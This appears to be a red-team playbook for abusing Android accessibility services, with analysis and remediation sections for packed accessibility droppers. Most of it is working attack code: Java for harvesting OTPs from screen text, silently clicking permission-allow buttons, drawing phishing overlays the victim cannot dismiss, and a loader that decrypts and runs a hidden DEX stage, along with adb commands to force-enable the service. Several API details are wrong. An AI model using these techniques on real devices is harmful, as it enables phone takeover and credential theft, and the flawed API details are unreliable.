# Android Accessibility Service Abuse — Field Playbook

## Scope & prerequisites

| Requirement | Detail |
|---|---|
| Test device | Physical handset or emulator you own, ideally Android 8.0–15 (behavior varies; overlay + gesture APIs stable from 8.0) |
| Root | Optional. Root or `adb shell settings put` on userdebug builds removes the manual-enable step; without it the operator (or the malware) must drive the Settings UI |
| Host tooling | `adb` (platform-tools), `aapt2`/`apkanalyzer`, `jadx`, `apktool`, `openssl`, `unzip`, `strings` |
| Authorization | Written scope covering the target device/tenant; accessibility grant = full remote control of the handset UI |
| Evidence capture | `logcat -c` before each phase; `dumpsys accessibility` snapshots before/after |

**When to use:** when assessing whether a target Android build can be coerced into enabling an accessibility service, or when triaging an APK that requests `BIND_ACCESSIBILITY_SERVICE` and ships gesture/overlay/event-recovery capabilities. Accessibility is the single highest-leverage non-root abuse primitive on modern Android: it grants UI read, UI write, synthetic input, and un-dismissable overlays in one permission.

---

## Capability matrix of a rogue accessibility service

| Primitive | API | What it buys the operator |
|---|---|---|
| UI event capture | `onAccessibilityEvent()` + `getEventType()` | every screen transition, typed text, push content |
| Screen text extraction | `AccessibilityNodeInfo.getText()`, `findAccessibilityNodeInfosByText()` | OTP codes, banking data, chat threads |
| Global navigation | `performGlobalAction()` (`GLOBAL_ACTION_BACK`, `_HOME`, `_RECENTS`, `_NOTIFICATIONS`, `GLOBAL_ACTION_POWER_DIALER`, `GLOBAL_ACTION_WINDOW_CONTENT_CHANGED`) | drive any app without touching the screen |
| Synthetic input | `dispatchGesture()` (API 24+), `AccessibilityNodeInfo.ACTION_CLICK` / `ACTION_LONG_CLICK` / `ACTION_SET_TEXT` | tap through permission dialogs, accept prompts, send messages |
| Overlay | `WindowManager` with `TYPE_ACCESSIBILITY_OVERLAY` | full-screen fake UI with **no** `SYSTEM_ALERT_WINDOW` grant, cannot be swiped away by the victim |
| Silent permission grant | Click `permission_allow_button` in the permission controller dialog | pre-grant runtime permissions the victim never saw |
| Node-driven install | Launch `ACTION_INSTALL_PACKAGE` intents via `GLOBAL_ACTION_*` / node clicks | sideload second-stage APKs |

---

## Requesting the permission

`BIND_ACCESSIBILITY_SERVICE` is signature-level and gated behind an explicit Settings toggle. There are three ways to reach that toggle.

### 1. Drive the Settings UI manually (no root)

**When to use:** unpatched retail device; the operator physically enables the service once, or the dropper automates the same flow.

1. Open Settings → Accessibility → Downloaded apps (path differs by OEM: `Settings > Accessibility > Installed apps`).
2. Select the app under test → enable the service → confirm the system warning ("This service will be able to observe and perform actions on your behalf").
3. Confirm registration from the host:

```bash
adb shell settings get secure enabled_accessibility_services
adb shell settings get secure accessibility_enabled
adb shell dumpsys accessibility | sed -n '/Enabled services/,/^$/p'
```

4. Capture the granted-service list as an artifact:

```bash
adb shell dumpsys accessibility > accessibility_after_grant.txt
```

### 2. Force-enable over adb (root / userdebug / emulator)

**When to use:** rooted test device or `userdebug` build where the toggle can be bypassed for repeatable regression runs.

1. Read the service component name from the APK manifest (must match the `<service>` `android:name`):

```bash
aapt2 dump xmltree --file AndroidManifest.xml target.apk | grep -A4 -i accessibilityservice
```

2. Grant and enable it:

```bash
adb shell settings put secure enabled_accessibility_services com.example.app/.MyAccessibilityService
adb shell settings put secure accessibility_enabled 1
```

3. Restart the app so the service binds:

```bash
adb shell am force-stop com.example.app
adb shell monkey -p com.example.app 1
```

4. Verify the service is live and bound:

```bash
adb shell dumpsys accessibility | grep -i -E "bound|Service\[" | head -40
adb logcat -d -s AccessibilityManagerService | tail -50
```

5. Revert after the test:

```bash
adb shell settings delete secure enabled_accessibility_services
adb shell settings put secure accessibility_enabled 0
```

### 3. Social-engineer the victim (the malware path)

**When to use:** emulating the real intrusion chain end-to-end.

1. Present the fake dialog that pretends to be a launcher, password manager, or anti-fraud update.
2. The fake dialog explains the benefit ("Enable assistant to protect your account") and links to `Settings.ACTION_ACCESSIBILITY_SETTINGS` with an `EXTRA_FRAGMENT` pointing at the target app.
3. The operator must still tap through the system confirmation; the service can then use `dispatchGesture` to tap "Allow" for anything that follows.
4. Log the full chain in the engagement report: user-grant event, service bound event, first overlay draw, first exfiltration.

---

## Companion service XML (how the fake dialog is shaped)

The service declares what it wants in `res/xml/accessibility_service_config.xml`; the manifest binds it.

```xml
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeWindowStateChanged|typeWindowContentChanged|typeViewScrolled"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:notificationTimeout="100"
    android:canRetrieveWindowContent="true"
    android:canPerformGestures="true"
    android:accessibilityFlags="flagReportViewIds|flagRetrieveInteractiveWindows|flagIncludeNotImportantViews"
    android:description="@string/accessibility_service_description"/>
```

```xml
<service android:name=".MyAccessibilityService"
    android:exported="false"
    android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
  <intent-filter>
    <action android:name="android.accessibilityservice.AccessibilityService"/>
  </intent-filter>
  <meta-data android:name="android.accessibilityservice"
             android:resource="@xml/accessibility_service_config"/>
</service>
```

**Triage rule:** `canRetrieveWindowContent="true"` + `canPerformGestures="true"` + `flagRetrieveInteractiveWindows` is the combination that separates a legitimate assistive service from a RAT. Flag it whenever all three appear together in a non-accessibility app.

---

## Remote UI automation primitives

### Reading the screen

**When to use:** harvesting OTPs, session tokens, or payment confirmation screens without root or screenshots.

1. Register for `typeWindowStateChanged` and `typeWindowContentChanged`.
2. On each event, walk the root node:

```java
AccessibilityNodeInfo root = getRootInActiveWindow();
root.getChild(0);                       // depth-first traversal
node.getText();                         // visible label / field value
node.getViewIdResourceName();           // stable selector, e.g. "com.bank.app:id/otp_field"
node.getClassName();                    // android.widget.EditText, android.widget.Button
node.getBoundsInScreen();               // Rect used to build gestures
```

3. Search directly by text when the target screen is known:

```java
List<AccessibilityNodeInfo> hits = findAccessibilityNodeInfosByText("Transfer");
```

4. Confirm node ids of interest on-device without writing the app — dump the view hierarchy of the target package and locate the resource ids:

```bash
adb shell dumpsys window windows | grep -E "mCurrentFocus|mFocusedApp"
adb shell uiautomator dump /sdcard/win.xml && adb pull /sdcard/win.xml .
grep -o 'resource-id="[^"]*"' win.xml | sort -u
```

### Clicking without touching the screen

**When to use:** accepting prompts, dismissing dialogs, silently granting permissions.

1. Locate the target node and perform the node action (cheapest, no timing issues):

```java
node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
node.performAction(AccessibilityNodeInfo.ACTION_LONG_CLICK);
```

2. When the node has no clickable parent, synthesize a gesture at the node's center:

```java
Rect b = node.getBoundsInScreen();
Path p = new Path();
p.moveTo(b.centerX(), b.centerY());
GestureDescription gesture = new GestureDescription.Builder()
    .addStroke(new GestureDescription.StrokeDescription(p, 0, 60))
    .build();
dispatchGesture(gesture, null, null);
```

3. Trigger the same via global actions for navigation:

```java
performGlobalAction(GLOBAL_ACTION_HOME);
performGlobalAction(GLOBAL_ACTION_BACK);
performGlobalAction(GLOBAL_ACTION_RECENTS);
performGlobalAction(GLOBAL_ACTION_NOTIFICATIONS);
```

4. Exercise the interaction from the host over adb to validate the primitive (sends a real gesture/tap):

```bash
adb shell input tap 540 1200
adb shell input swipe 540 1800 540 600 300
adb shell input keyevent KEYCODE_ENTER
adb shell input text "hello"
```

### Silently granting runtime permissions

**When to use:** persistence phase — the operator wants SMS, contacts, camera, or notification-listener access without a visible prompt.

1. Open the permission dialog by launching the target app (the service may already control the flow).
2. Find the allow button node and click it:

```bash
adb shell uiautomator dump /sdcard/perm.xml && adb pull /sdcard/perm.xml .
grep -o 'resource-id="[^"]*permission_[a-z_]*_button"' perm.xml | sort -u
```

3. Expected node ids: `com.android.permissioncontroller:id/permission_allow_button`, `permission_allow_foreground_service_button`, `permission_allow_one_time_button` (API 31+).
4. Click via the service (`findAccessibilityNodeInfosByViewId("com.android.permissioncontroller:id/permission_allow_button")` → `performAction(ACTION_CLICK)`).
5. Verify the grant from the host:

```bash
adb shell dumpsys package com.example.app | grep -A3 "runtime permissions"
adb shell cmd appops get com.example.app | head -40
```

### Drawing un-dismissable overlays

**When to use:** credential phishing, fake payment screens, tap-jacking the victim's own apps.

1. Add the overlay window from inside the service (no `SYSTEM_ALERT_WINDOW` needed because `TYPE_ACCESSIBILITY_OVERLAY` is granted implicitly to accessibility services):

```java
WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
int type = TYPE_ACCESSIBILITY_OVERLAY;           // API 22+, requires the service to be running
wm.addView(overlayView, new WindowManager.LayoutParams(
    WindowManager.LayoutParams.MATCH_PARENT,
    WindowManager.LayoutParams.MATCH_PARENT,
    type,
    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE,
    PixelFormat.TRANSLUCENT));
```

2. `FLAG_NOT_TOUCHABLE` = pure visual overlay (phishing screen the victim must interact with through a separate gesture path); omit it = the overlay intercepts all touches, including the back button, and the victim cannot dismiss it.
3. Draw the overlay only while the target app is in the foreground (`typeWindowStateChanged` + `packageName` check) so it does not look out of place.
4. Capture the screen during the test as evidence:

```bash
adb exec-out screencap -p > overlay_active.png
```

---

## Packed accessibility droppers

**When to use:** the APK you received installs no spyware classes on disk — the accessibility module is only in memory. Classic packed-dropper pattern, ATT&CK **T1406.002**. Known commercial variant: ClayRat v3.0.8, which couples its Accessibility RAT with a staged payload hidden under `assets/`.

### Identifying a packed dropper

1. Unpack and list the asset payload:

```bash
unzip -l target.apk | grep -E "assets/.*\.(dat|bin|enc|dex|jar)$"
```

2. Confirm the host APK's own classes are just a loader — count DEX classes and look for a single entry point:

```bash
jadx -d out target.apk
find out -name "*.java" | wc -l
grep -rn "DexClassLoader\|InMemoryDexClassLoader\|PathClassLoader" out/ | head
```

3. Look for a hard-coded AES key/IV in the loader (search string pools):

```bash
strings out/resources/*/res/values/strings.xml 2>/dev/null | head
grep -rniE "AES/CBC|PKCS5Padding|IvParameterSpec|SecretKeySpec" out/ | head -20
```

4. Extract candidate blobs and brute-check the entropy/header:

```bash
unzip -p target.apk assets/payload.enc > payload.enc
file payload.enc; xxd payload.enc | head -4
```

### The reference loader pattern (verify against the target)

Encrypted asset → AES/CBC decrypt → DEX written to private dir → `DexClassLoader` load:

```java
byte[] blob = readAsset("payload.enc");
Cipher c = Cipher.getInstance("AES/CBC/PKCS5Padding");
SecretKeySpec key = new SecretKeySpec(hex("A1..."), "AES");
c.init(Cipher.DECRYPT_MODE, key, new IvParameterSpec(iv));
byte[] dex = c.doFinal(blob);
DexClassLoader cl = new DexClassLoader(writeTemp(dex), getCodeCacheDir().getPath(), null, getClassLoader());
cl.loadClass("com.clayrat.Core").newInstance();
```

### Decrypting the stage yourself

**When to use:** you want the real spyware classes for analysis (IOCs, persistence logic, C2 addresses).

1. Recover the key/IV from the loader source (JADX output) — they sit next to the `SecretKeySpec`/`IvParameterSpec` calls.
2. Decrypt the asset with OpenSSL (strip PKCS#5 padding handled automatically by `openssl enc`):

```bash
openssl enc -d -aes-256-cbc -K <hexkey> -iv <hexiv> -in payload.enc -out payload.dex
file payload.dex; xxd payload.dex | head -2
```

3. Load the recovered DEX into a decompiler:

```bash
jadx -d out_stage payload.dex
grep -rnE "http[s]?://|ws[s]?://|\.onion|base64|getDeviceId|AccessibilityService" out_stage/ | head -40
```

4. Recover the in-memory class set at runtime from the device (rooted target):

```bash
adb shell su -c "ls -l /data/data/com.example.app/code_cache/"
adb shell su -c "cat /proc/$(adb shell pidof com.example.app | tr -d '\r')/maps | grep -i dex"
```

5. Diff package presence between static APK and device:

```bash
adb shell pm list packages | grep -i clayrat
adb shell dumpsys package com.example.app | grep -i "code_cache\|dex"
```

### Behavioural markers of a packed accessibility RAT

| Marker | Where to look |
|---|---|
| `assets/*.dat` blob + AES key in loader | `unzip -l`, JADX `SecretKeySpec` |
| `DexClassLoader` over `getCodeCacheDir()` | JADX `grep DexClassLoader` |
| `com.clayrat.Core` entry class | strings in decrypted DEX |
| Accessibility service with no visible UI features | manifest + `res/xml/*accessibility*` |
| Real-time overlay + gesture dispatch | `dispatchGesture`, `TYPE_ACCESSIBILITY_OVERLAY` in stage DEX |

Correlate the sample's package name, certificate fingerprint, C2 domains, and asset filenames against published ClayRat v3 indicator sets when triaging, and report the shared infrastructure across your estate.

---

## Validation of the compromise (operator's checklist)

**When to use:** confirming end-to-end control of the handset before writing the finding.

1. Confirm the service is registered and bound:

```bash
adb shell settings get secure enabled_accessibility_services
adb shell dumpsys accessibility | grep -iE "bound services|installed services"
```

2. Confirm screen content capture works — ask the service to log node text of the current window, then check:

```bash
adb logcat -d | grep -iE "AccessibilityService|node_text|overlay" | tail -100
```

3. Confirm synthetic input works by dispatching a gesture that opens the notification shade and screenshot it:

```bash
adb exec-out screencap -p > before.png
adb shell input swipe 540 10 540 900 200
adb exec-out screencap -p > shade.png
```

4. Confirm overlay privilege without any `SYSTEM_ALERT_WINDOW` grant:

```bash
adb shell dumpsys package com.example.app | grep -i SYSTEM_ALERT_WINDOW
```

5. Confirm data reachable by the service (OTP/app content) by extracting the target app's window via `uiautomator dump` and comparing against what the service logged.
6. Record the full sequence of `settings put`/`settings get` and `dumpsys` output in the evidence folder.

---

## Remediation guidance to hand to the client

| Control | Action |
|---|---|
| Accessibility hygiene | MDM policy `DISALLOW_ENABLE_ACCESSIBILITY_SERVICE`; alert when a non-assistive package is enabled |
| Detection rule | Alert on `enabled_accessibility_services` containing a package that also ships gesture + overlay + `canRetrieveWindowContent` |
| Overlay abuse | Watch for apps holding accessibility + `TYPE_ACCESSIBILITY_OVERLAY` windows outside foreground app context |
| Packed loaders | Flag DEX written to `code_cache` at runtime by non-Play apps; scan `assets` for high-entropy blobs |
| Lifecycle | Force-stop + revoke accessibility grant on suspected devices; rotate credentials entered while the service was active |
| Version notes | Gesture dispatch requires API 24+; `TYPE_ACCESSIBILITY_OVERLAY` requires API 22+; `ACTION_SET_TEXT` and one-time permission buttons differ on API 31+ — retest per API level |
